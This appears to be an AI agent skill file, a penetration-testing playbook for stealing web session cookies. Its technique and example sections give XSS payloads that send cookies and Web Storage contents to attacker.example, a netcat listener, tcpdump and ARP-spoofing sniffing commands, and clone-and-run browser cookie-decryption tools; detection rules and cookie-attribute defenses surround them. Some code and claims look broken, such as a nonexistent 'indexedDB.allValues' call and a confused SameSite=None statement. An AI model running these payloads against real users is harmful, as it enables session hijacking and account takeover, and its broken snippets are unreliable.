---
name: steal-web-session-cookie
description: "Steals and analyzes web session cookies via XSS, MitM, browser-profile extraction, and client-side storage. Covers how session tokens leave the browser, detection signals, validation, and the cookie-attribute defenses (HttpOnly/Secure/SameSite) that block each path. Use when hunting session hijacking, testing XSS-to-cookie exfiltration, validating cookie security, or debugging cross-origin cookie scope. Chains: cookie theft + no-step-up password change = persistent ATO."
sources: hackerone_public, owasp_cheat_sheets, owasp_wstg, cwe_catalog, capec_catalog, mitmproxy_docs, github_community
report_count: 6
---

> Note: this skill covers authenticated-user session-cookie theft (the delivery/impact stage of account takeover), not credential guessing. The "Steal Web Session Cookie" name here means: get an authenticated user's valid session token into an attacker-controlled channel so the attacker can replay it as that user. Chain with `hunt-idor` or `hunt-mfa-bypass` when cookie theft is combined with password/account-control flaws for a complete takeover.

## 1. Overview

A web session token (cookie, localStorage value, or token in memory) is the bearer of the authenticated identity. **Stealing it = becoming the victim for the rest of that session's lifetime** — no password needed, no credentials to guess. The same token can usually be replayed against the API (even with a fresh IP), which makes it a stronger primitive than a password in many cases.

Three delivery families, all sovereign:

1. **Read it from the browser** — XSS `document.cookie`, access to `localStorage`/`sessionStorage`/`IndexedDB`, or a malicious extension/add-on. Blocked by `HttpOnly`.
2. **Catch it in flight** — unencrypted HTTP, a MitM proxy (mitmproxy with a CA), ARP/DNS spoofing, public-Wi-Fi sniffing, or a compromised TLS interception stack. Blocked by `Secure` + TLS everywhere.
3. **Ask the browser to send it** — CSRF uses the browser's automatic Cookie header; an attacker side-channel (open redirect, Referer leak) can carve the token out of an outbound request. Blocked by `SameSite` + CSRF tokens.

The canonical kill chain is: **XSS → `document.cookie` → exfiltrate to attacker → replay in Burp/Browser → full account takeover**. Validation is: stolen token must work as a live session on the victim's account; decoding/forging is not impact, a live authenticated action is.

## 2. Prerequisites

- **Authorization**: explicit written permission to test the target application and its users. Unauthorized session-stealing activity is a crime in most jurisdictions.
- **Test account**: a sandbox user, and a second "victim" test account for validation (the impact is always takeover of an account you do NOT control).
- **Browser access**: your own browser profile is fine for metaproof; stealing a *victim's* session requires the victim's browser/profile to be reachable (local session, a dev-shared profile, or a real-user test within scope).
- **Network tooling**: mitmproxy (with its CA trusted in the test browser), Burp Suite Pro (Proxy + Repeater + Collaborator), tcpdump/Wireshark, and a listener (netcat / Python http.server) for inbound beacons.
- **HTTP literacy**: `Cookie`, `Set-Cookie`, `Referer`, `Origin`, `Access-Control-Allow-Origin` headers and how they interact with cross-origin flows.
- **Authorization model**: know the trust boundary — which endpoints require the cookie, and whether the app keys off the cookie (not the forged `sub` in a JWT) for identity.

## 3. Signals (detection / indicators)

Session-stolen tokens behave like outliers, not like normal user traffic. Correlate across auth logs, network captures, and app access logs:

| Signal | Rule of thumb | Caveat |
|---|---|---|
| **Multi-IP in impossibly short window** | Same `session_token` from `>1` distinct `source_ip`, `MAX(timestamp)-MIN(timestamp) < 300s` | Corporate VPN, load-balancer, and NAT can legitimately split a user across IPs — need a behavioral baseline |
| **Impossible travel** | DistanceBetween(locations) / (time diff) > ~900 km/h | Uses known home/office geolocations as the baseline; false positives spike on traveling users |
| **User-agent / device fingerprint change mid-session** | A legitimate session should hold a consistent `User-Agent`; sudden change = likely hijack | Dev tools / responsive testing legitimately change UA — baseline first |
| **Concurrent logins on multiple devices** | Same session ID active across different browsers/devices simultaneously | Multi-tab is normal; detect by distinct browser profiles, not tabs |
| **Unexpected session persistence** | Token lives far beyond its declared Max-Age/Session expiry | Consolidation: tokens without expiry that are supposed to be short-lived = finding |
| **XSS → cookie exfil correlation** | A JavaScript-execution event (WAF/XSS alert) precedes a cookie-bearing outbound request | WAF logs are the leading indicator; the exfil payload itself is often encrypted/TLS |
| **Non-Secure cookie over HTTP** | `Set-Cookie` on an HTTP response, or `Secure` missing | The app is reachable over both HTTP+HTTPS, or a redirect is broken |

**Detection move**: do not flag a single signal. Score them (IP change +5, impossible travel +10, concurrent-device +10, UA change +5, XSS-precedes-exfil +15) and block/step-up at a tunable threshold.

## 4. Techniques

### 4.1 XSS → `document.cookie` exfiltration (primary path; blocked by HttpOnly)
A `<script>` in any scope that can read the cookie (or any `localStorage`/`sessionStorage`) sends the token to an attacker host.
```js
// common payloads
fetch('https://attacker.example/steal?c='+document.cookie);
fetch('https://attacker.example/steal', {method:'POST', body:btoa(document.cookie)});
new Image().src='https://attacker.example/steal?c='+document.cookie;
// full client-side profile
let p={'cookies':document.cookie,'ls':JSON.stringify(localStorage),'ss':JSON.stringify(sessionStorage),'ua':navigator.userAgent};
fetch('https://attacker.example/collect',{method:'POST',body:JSON.stringify(p)});
```
**Notes**: `document.cookie` only returns the cookie's you can read — HttpOnly cookies are excluded, so the payload is the proof of what is *not* HttpOnly-attached; third-party/subdomain XSS (`*.parent.com`) reads cross-scope cookies.

### 4.2 Client-side storage theft (`localStorage`, `sessionStorage`, IndexedDB)
No cookie attribute blocks JavaScript from reading Web Storage — the storage is *always* JS-accessible, so `HttpOnly` is irrelevant here. Only defense is not to put tokens there.
```js
localStorage.getItem('token');                        // XSS → full exfil
fetch('https://attacker.example/t?t='+localStorage.token);
indexedDB.allValues;                                // same, plus a whole DB
```
**Why it matters**: a single stored-JWT or stored-session-token in `localStorage` means one XSS discloses every token for that origin. Migrate to `HttpOnly; Secure; SameSite=Strict` cookies (or a BFF) — do not store auth tokens in Web Storage.

### 4.3 MitM / network interception
- **Plain HTTP**: unencrypted traffic exposes the `Cookie` header to any sniffer.
  ```bash
  sudo tcpdump -i eth0 -A -s 0 'tcp port 80 and (((ip[2:2] - ((ip[0]&0xf)<<2)) - ((tcp[12]&0xf0)>>2)) != 0)' | grep -i 'cookie\|session'
  ```
- **HTTPS with a CA**: mitmproxy intercepts with its own CA — it decrypts TLS between client and proxy, then re-encrypts to the server. Set `mitmproxy --mode transparent --showhost`, trust the CA in the test browser, then filter the flow list for cookie-bearing traffic.
- **ARP spoofing / DNS spoofing**: position yourself between victim and gateway (authorized only) with `arpspoof` or Bettercap's `net.probe` + `arp.spoof`, then `net.sniff` for `Cookie` / `Set-Cookie` traffic.

### 4.4 Browser-profile extraction (Cookie-Monster family)
For a **local** session (the victim's profile is on the machine you control), dump and decrypt the browser's cookie database:
- Chromium: `Cookies` / `Login Data` → decrypt with the local encryption key (`Local State` file + app-bound key on Chrome/Edge 127+).
- Firefox: `logins.json` + `key4.db` per `profiles.ini`.
Tools: `Ares-21/CookieMonster` (Python, dumps all saved cookies), `KingOfTheNOPs/cookie-monster` (BOF — extracts WebKit Master Key, runs from inside the browser's app directory; fileless copies of `Cookies`/`Login Data`), and `ProfessionallyEvil/cookie-monster` (data-exfiltration-flavored, hiding data in session cookies). **Limit**: the exfiltrator must run from the browser's app directory on modern Chromium, or the app-bound key cannot be read.

### 4.5 Replay / takeover
The stolen token is now the attacker's session:
1. Set it as your own cookie (`Cookie: session=<stolen>`).
2. Replay against the app (browser devtools, Burp Repeater, or raw curl).
3. Confirm by hitting a privileged endpoint (`/my-account`, `/admin`).
4. Optional chain: `XSS → steal → password-change without step-up → new password from the stolen cookie → persistent ATO` (the attacker locks the victim out from any IP).

### 4.6 CSRF cross-site cookie sending
A cross-site form/link that hits a state-changing endpoint makes the browser attach the session cookie automatically. `SameSite=Strict` (or `Lax`) plus a CSRF token neutralizes this. Note: CSRF *sends* the cookie; it does not *steal* it into the attacker's hands. Distinguish from exfiltration.

### 4.7 Side-channel / token-in-URL leakage
If the app reflects a session token in the URL (query string) and links to a third-party resource, the browser sends the `Referer` with the token. Also test open-redirect chains. This is a leakage/redirect finding, not a direct cookie-theft primitive — but it is how the token reaches an attacker.

## 5. Validation

**Demonstrate, don't theorize.** A finding is only valid when a real account changes state:

1. **On your own test account** (minimal, quick): capture a session cookie via the technique, replay it in a fresh browser/proxy, confirm access to a page that requires auth. If the technique can't do this *for you*, it's blocked in that context and the edge-case rules below apply.
2. **On a second account you do NOT control** (the real test): you must take the victim account (test account B) from attacker-A's session. Proof = log into B's account as yourself from a clean session using only the stolen token.
3. **OOB / blind confirmation**: for XSS that exfiltrates via a third-party or out-of-band channel (Collaborator, attacker `fetch` over the network), confirm the data arrived by reading the attacker side, not by the response body.
4. **Chain impact**: combine cookie theft with a no-step-up password change to show persistent, IP-independent takeover + victim lockout. If the app keys off the cookie, not the `sub`, a forged JWT is irrelevant — that is a different primitive (`hunt-jwt-crypto`).

**What is not impact**: decoding a stolen token offline, forging a token that the server rejects, or taking over an account you already control. Distinguish "redeemable" vs "actually used".

## 6. FP rules (avoid these false positives)

| Claim | Why it's wrong / how to check |
|---|---|
| "Cookie leaked via XSS" | Only the non-HttpOnly cookies leak via `document.cookie`; if all cookies are `HttpOnly`, the payload gets nothing. Confirm which cookies the payload actually returns. |
| "MitM stolen cookie" | Only covers the non-`Secure` cookies over HTTP/plain-TLS. If the app is HTTPS-only with `Secure` cookies, the network path is inert. Verify the cookie carried the `Secure` attribute. |
| "LocalStorage token = session theft" | It's Web-Storage disclosure (a storage/JS-access issue), not a transmitted cookie. Report separately; the mitigation (HttpOnly cookie) does not apply. |
| "Multiple IPs on one session = hijack" | Corporate VPN, NAT, and CDN edge often split a user across IPs. Require baseline/geolocation correlation before flagging. |
| "Referer contains token = stolen session" | It's an open-redirect/URL-handling finding. The token reached an attacker only if there is a real XSS/CORS path, or the victim actually clicks the link. |
| "SameSite=None cookie = stolen session" | `SameSite=None` is only dangerous with `Secure` missing (CSRF/cookie sent cross-site). It does not, by itself, enable theft. |
| "Session fixation = cookie theft" | Different primitive (CWE-384): attacker forces a *known* session ID, then the victim authenticates into it. Distinguish from stealing an already-authenticated token. |

## 7. Edge cases

- **`Secure` breaks the sniffing path**: `Secure` cookies are never sent over plain HTTP, so tcpdump/ARP-spoofing yields nothing. Both `Secure` and `HttpOnly` must be present for defense-in-depth; `Secure` alone does not stop XSS theft and `HttpOnly` alone does not stop MitM.
- **SameSite vs MitM**: `SameSite=Strict/Lax` only gates cross-site sending; a MitM on the same origin or a stolen token replayed by the attacker is unaffected. Do not treat SameSite as a cookie-stealing countermeasure.
- **Chrome/Edge 127+ app-bound encryption**: modern Chromium encrypts cookie v20 with an app-bound key; without `cookie_monster --system` (or running from inside the browser's app directory), you cannot decrypt cookies from a separate process. Firefox uses a different key-store (`key4.db` + `logins.json`).
- **Subdomain cookie scope**: a `Domain=parent.com` cookie is readable by any `*.parent.com` subdomain. A stored XSS on `login.parent.com` reads the same session as the parent. Verify `Domain` in `Set-Cookie` before scoping the risk.
- **Web Workers do not isolate secrets**: workers expose a message interface; tokens still flow to the main thread's `fetch`/XSS if the token is accessible from there. Prefer an HttpOnly cookie on the server.
- **All three attributes together**: `Set-Cookie: __Host-SID=<token>; path=/; Secure; HttpOnly; SameSite=Strict` is the target configuration; `__Host-` prefix requires `Secure`, no `Domain`, and `path=/`.
- **JWT in localStorage**: one XSS discloses the JWT for the whole session—not just the cookie. Treat as a storage issue; the fix is server-side revocation/renew + not storing in Web Storage.
- **Concurrent legitimate sessions**: a user with a corporate device + a phone accessing the app is normal. The signal is *same-token, same-time, different-device*.
- **CSRF + no-HttpOnly = chain**: `document.cookie` (non-HttpOnly) + a cross-site request that the browser auto-sends is not a single flat finding — they are two independent primitives. Report them separately.
- **Token goes out over TLS**: a cookie exfiltrated over HTTPS is useless to a plain network sniffer, but still a real XSS finding — the exfil payload is not the session, the browser sends it.

## 8. Examples

**8.1 XSS cookie exfiltration → replay**
```bash
# XSS in a guestbook (stored)
<script>fetch('https://attacker.example/steal?c='+btoa(document.cookie))</script>
# Netcat listener catches the POST
nc -lvnp 80
# attacker decodes: echo '<base64>' | base64 -d
# replay as your session
Cookie: session=<stolen_value>
# confirm: GET /admin → 200
```

**8.2 mitmproxy transparent HTTPS capture (authorized lab)**
```bash
mitmproxy --mode transparent --showhost
# trust mitmproxy CA in the test browser, then:
# flow list filtered: ~q & ~u http[s]   → cookie-bearing flows
```

**8.3 tcpdump unencrypted cookie (plain HTTP)**
```bash
sudo tcpdump -i eth0 -A -s 0 'tcp port 80 and (((ip[2:2] - ((ip[0]&0xf)<<2)) - ((tcp[12]&0xf0)>>2)) != 0)' | grep -i 'cookie\|session'
```

**8.4 Cookie-Monster decrypt Chromium cookies (authorized local session)**
```bash
git clone https://github.com/Ares-21/CookieMonster.git && cd CookieMonster && pip install -r requirements.txt && python3 cookiemonster.py
# decrypt.py -k <key> -o cookies -f ChromeCookies.db
```

**8.5 Legitimate multi-IP baseline vs theft**
```
# flag if: same session_token, 2+ distinct IPs, <5 min apart, + impossible travel + UA change
# legit: same token, same IP, multiple tabs / multiple devices
```

## 9. Sources

- **OWASP Session Management Cheat Sheet** — `Secure`, `HttpOnly`, `SameSite` semantics; Web Storage prohibition on tokens; HTTPS-for-the-entire-session requirement; `__Host-` prefix guidance. (cheatsheetseries.owasp.org)
- **OWASP HTML5 Security Cheat Sheet** — `localStorage`/`sessionStorage`/`IndexedDB` are always JS-accessible; one XSS discloses them all; don't host multiple apps on one origin. (cheatsheetseries.owasp.org)
- **OWASP WSTG 4.2/4.1 — Testing Cookies Attributes** — `Secure`, `HttpOnly`, `SameSite=Strict|Lax|None; Secure`, strong-practice cookie string. (owasp.github.io)
- **CWE-565** — Reliance on Cookies without Validation and Integrity Checking. (cwe.mitre.org)
- **CWE-614** — Sensitive Cookie in HTTPS Session Without 'Secure' Attribute. (cwe.mitre.org)
- **CWE-384** — Session Fixation. (cwe.mitre.org)
- **CAPEC-21** — Exploitation of Trusted Identifiers (session ID, cookie). (capec.mitre.org)
- **mitmproxy docs** — transparent mode, CA, flow interception, `CONNECT` flow. (docs.mitmproxy.org)
- **Hackers Manifest — Session Attacks** — tcpdump filter, arpspoof, Bettercap, Wireshark cookie filter. (hackersmanifest.com)
- **SC Media — Session Hijacking** — detection logic: multi-IP <5min, impossible-travel query, XSS-to-theft correlation, SIEM deployment. (scworld.com)
- **CrowdStrike — What is Session Hijacking** — detection methods: IP/geolocation change, concurrent logins, UA/device mismatch, abnormal request patterns, session persistence. (crowdstrike.com)
- **netwrix — Detect Session Hijacking** — IDS/IPS, anomaly detection, indicators: unexpected logouts, unusual activity, MFA-prompt spam from unfamiliar location. (netwrix.com)
- **GitHub — Ares-21/CookieMonster** — Python post-exploitation browser-cookie collector. (github.com)
- **GitHub — KingOfTheNOPs/cookie-monster** — BOF for Edge/Chrome/Firefox cookie + Login Data extraction, app-bound key handling. (github.com)
- **GitHub — professionallyevil/cookie-monster** — exfiltration-flavored data-exfil proof-of-concept. (github.com)
- **RedFoxRecon / various — XSS cookie theft to account takeover** — Burp Collaborator payload (`fetch(`http://collab`, `document.cookie`)), replay in Repeater. (redfoxrecon.com)
